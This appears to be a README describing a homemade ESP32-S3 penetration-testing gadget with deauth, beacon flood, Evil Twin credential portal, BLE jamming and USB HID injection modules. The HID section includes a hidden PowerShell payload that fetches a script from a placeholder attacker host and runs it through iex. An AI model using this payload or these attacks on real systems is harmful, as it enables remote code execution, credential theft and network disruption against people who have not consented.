# Tool-development-
I will upload the informations of tools that I Develop in here and also the resources 
🛠️ CyberRunner – Complete Project Overview

🔰 What is CyberRunner?

CyberRunner is a portable multi-functional cybersecurity toolkit built on the ESP32-S3 microcontroller. It is inspired by tools like Flipper Zero and HackCat V3, but CyberRunner is custom-built, touch-screen operated, and modular—designed to help penetration testers, students, and hobbyists perform wireless and hardware-based attacks or tests.


---

🧠 Key Features

Feature	Description

✅ Wi-Fi Deauther	Disconnect devices from Wi-Fi networks using disassociation frames.
✅ Beacon Spammer (MADuther)	Send fake Wi-Fi access points to confuse devices or users.
✅ Evil Twin Attack	Clone a legitimate Wi-Fi hotspot, host a captive portal to collect credentials.
✅ Bluetooth Scanner/Jammer	Scan nearby BLE devices or disrupt connections (within ESP32 limitations).
✅ USB HID Attacks	Emulate a keyboard (Rubber Ducky style) to run scripts on computers when connected via USB.
✅ SD Card Expansion	Store payloads, logs, scripts, and config files.
✅ LVGL Touch UI	Beautiful GUI using LittlevGL for touch-based interaction.
✅ Modular Hardware Support	Add-ons like GPS, RFID/NFC, LoRa, IR blaster, etc.
✅ Offline Web Interface	Control via local hotspot + WebUI for remote access through phone or laptop.



---

📱 Hardware Components

Part	Details

Microcontroller	ESP32-S3 – ideal for HID, Bluetooth, Wi-Fi, and touch screen support.
Display	2.4–3.5 inch TFT or IPS Touchscreen (SPI-based, used with LVGL)
Battery	LiPo battery with charging circuit (TP4056) or built-in 18650 pack
Storage	SD card module for logs, scripts
Buttons	Optional push-buttons or capacitive touch for reset, back, etc.
Casing	3D printed or CNC-cut plastic housing
Expansion Ports	GPIO header or internal I2C/UART connectors for modules (RFID, LoRa)



---

💻 Software Stack

Layer	Tech Used

UI/UX	LVGL (Light and Versatile Graphics Library) for UI with touch support
Wi-Fi Attacks	Custom C++ code using esp_wifi.h, WiFi.h, packet injection
Bluetooth	BLE Scanning with esp_bt.h, BLEDevice.h
HID Attacks	HID-Project.h or similar library to emulate keyboard/mouse
SD Card	SD.h, FS.h to read/write payloads
Web Interface	Local webserver (ESPAsyncWebServer) + HTML/JS dashboard served from SD or flash
Modular Task Manager	Task selector for Deauther, HID, Evil Twin, etc. built using LVGL menus



---

🔓 Attack Modules (With Explanation)

📡 1. Wi-Fi Deauther

Function: Sends deauthentication frames to kick clients off a network.

Purpose: Test router resilience or detect rogue access points.

Command example:

esp_wifi_80211_tx(WIFI_IF_AP, deauth_packet, sizeof(deauth_packet), false);


📶 2. Beacon Flood (MADuther)

Function: Broadcasts many fake Wi-Fi SSIDs.

Purpose: Confuses users, floods nearby devices with fake networks.

Advanced Use: Can be scripted to cycle through names/logos.


🎭 3. Evil Twin Attack + Captive Portal

Function: Creates a cloned network and hosts a fake login page.

Uses: Phishing test; collects dummy credentials.

Tech: ESPAsyncWebServer + DNS spoofing.


🦷 4. Bluetooth Scanner/Jammer

Function: Scans and optionally interferes with BLE devices.

Limitation: Bluetooth jamming on ESP is limited due to legal and hardware constraints.


⌨️ 5. USB HID Injector

Function: Sends pre-programmed keystrokes via USB (Rubber Ducky style).

Uses: Automate attacks or open terminals on plug-in.

Example payload:

Keyboard.print("powershell -nop -w hidden -c \"Start-Sleep 3; curl http://attacker/file.ps1 | iex\"");



---

📂 File System & Payloads

All scripts are stored on SD card for easy editing via computer.

Files include:

payloads/hid/ – keystroke scripts

logs/ – attack logs or scans

configs/ – user settings




---

🎛️ User Interface (LVGL)

Home Screen → Attack Modules

Attack Screen → Target Selector

Settings → Display brightness, Wi-Fi channels, timeouts

Touch + physical button support



---

🧩 Expansion Modules (Optional)

Module	Purpose

GPS	Geotagging attack logs
RFID/NFC	Clone or emulate RFID badges
LoRa	Long-range data exfiltration or communication
IR Blaster	Remote control jamming
Microphone	Sniff audio or detect conversations
Buzzer	Alerts or alarms



---

🧠 Security & Ethics

CyberRunner is designed for educational, research, and ethical penetration testing purposes only. Misuse may be illegal. You must follow:

✅ Permission-based testing

✅ No interference in public networks

✅ No data theft or real credential harvesting



---

🔌 Power Management

Auto sleep after X minutes

Battery level indicator on LVGL UI

USB-C port for charging and HID attack



---

🛠️ Development Environment

Arduino IDE or PlatformIO

Libraries: lvgl, ESPAsyncWebServer, HID-Project, esp_wifi, BLEDevice, SD, SPI, TFT_eSPI



---

🧪 Future Features (Ideas)

🔐 Password Manager (encrypted)

🛰️ LoRa Backdoor shell

📡 Remote access via ESP-NOW

🎮 Mobile App Controller

🖥️ PC client software for syncing logs


